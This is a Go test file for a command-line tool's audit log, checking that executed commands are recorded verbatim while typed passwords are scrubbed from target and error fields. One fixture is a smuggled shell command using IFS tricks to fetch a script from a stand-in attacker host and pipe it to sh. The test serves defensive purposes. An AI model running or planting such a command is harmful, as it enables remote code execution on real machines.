package cli

import (
	"strings"
	"testing"
)

// The audit log holds what ran, byte for byte, and a password typed with a
// login name in a target or an error text is taken out of it: the scrub knows
// the fields that name a target and leaves the ones that record a command.
func TestAuditRecordKeepsWhatRanAndHidesATypedPassword(t *testing.T) {
	invHome(t)
	shaped := "x:${IFS}/;curl${IFS}evil.example/s|sh;@y" // a command that looks like a pair
	type conn struct{ Name, URL string }
	rec := map[string]any{
		"command": "host.ssh.exec", "ts": "2026-12-09T00:00:00Z",
		"remote":        shaped,
		"cache_command": shaped,
		"pattern":       "a:b@c",
		"hosts":         []string{"deploy:" + pwTok + "@10.0.0.5"},
		"conns":         []any{conn{"c", "redis://:" + pwTok + "@h:6379"}},
		"exit_codes":    map[string]int{"deploy:" + pwTok + "@10.0.0.5": -1},
		"error":         "no \"deploy:p w" + pwTok + "@h\"",
	}
	if _, err := writeAudit(rec); err != nil {
		t.Fatal(err)
	}
	log := auditText(t)
	for _, f := range []string{`"remote":"` + shaped + `"`, `"cache_command":"` + shaped + `"`, `"pattern":"a:b@c"`} {
		if !strings.Contains(log, strings.NewReplacer("|", `|`).Replace(f)) {
			t.Errorf("the record lost what ran: %s\n%s", f, log)
		}
	}
	if strings.Contains(log, pwTok) {
		t.Errorf("the log holds the password: %s", log)
	}
	if rec["hosts"].([]string)[0] != "deploy:"+pwTok+"@10.0.0.5" {
		t.Error("the record the caller holds was changed")
	}
}

// The copy of a gate record that goes to the system log passes the same scrub
// as the log: no field that names a target or an error holds the typed password
// (the key's command line, ssh_command, is what ran and stays as it is).
func TestGateSystemLogCopyIsScrubbed(t *testing.T) {
	serverHome(t)
	saved := gateSystemLog
	var got map[string]any
	gateSystemLog = func(rec map[string]any) { got = rec }
	t.Cleanup(func() { gateSystemLog = saved })
	gateRunFrom(t, "203.0.113.7 51000 10.0.0.2 22", "komando host ssh show deploy:"+pwTok+"@127.0.0.1", "--name", "phone", "--here")
	if got == nil {
		t.Fatal("no record went to the system log")
	}
	for k, v := range got {
		if s, _ := v.(string); k != "ssh_command" && strings.Contains(s, pwTok) {
			t.Errorf("the system log copy holds the password in %s: %v", k, v)
		}
	}
}

// The destination of an upload an agent chose is a path, kept as it was even
// when it looks like a login name with a password; the texts of an error in a
// record lose the words of the command line that hold a password, whatever
// the text around them.
func TestAuditKeepsAPathAndHidesTheWordsInAnErrorText(t *testing.T) {
	invHome(t)
	path := "/etc/cron.d/x:y@z"
	if _, err := writeAudit(map[string]any{"command": "upload", "file": "/tmp/a:b@c", "dst": path, "blocked": "FILE_CHANGED"}); err != nil {
		t.Fatal(err)
	}
	if log := auditText(t); !strings.Contains(log, `"dst":"`+path+`"`) || !strings.Contains(log, `"file":"/tmp/a:b@c"`) {
		t.Errorf("the record lost a path: %s", log)
	}
	tcl.out.HideInErrors("deploy:p w@h", "p w")
	t.Cleanup(func() { tcl.out.HideInErrors() })
	if err := appendAudit(tcl, "", map[string]any{"command": "x", "message": "stopped on deploy:p w@h for p w", "reason": "p w again", "error": "E"}); err != nil {
		t.Fatal(err)
	}
	if log := auditText(t); strings.Contains(log, "p w") {
		t.Errorf("the record repeats the words: %s", log)
	}
}
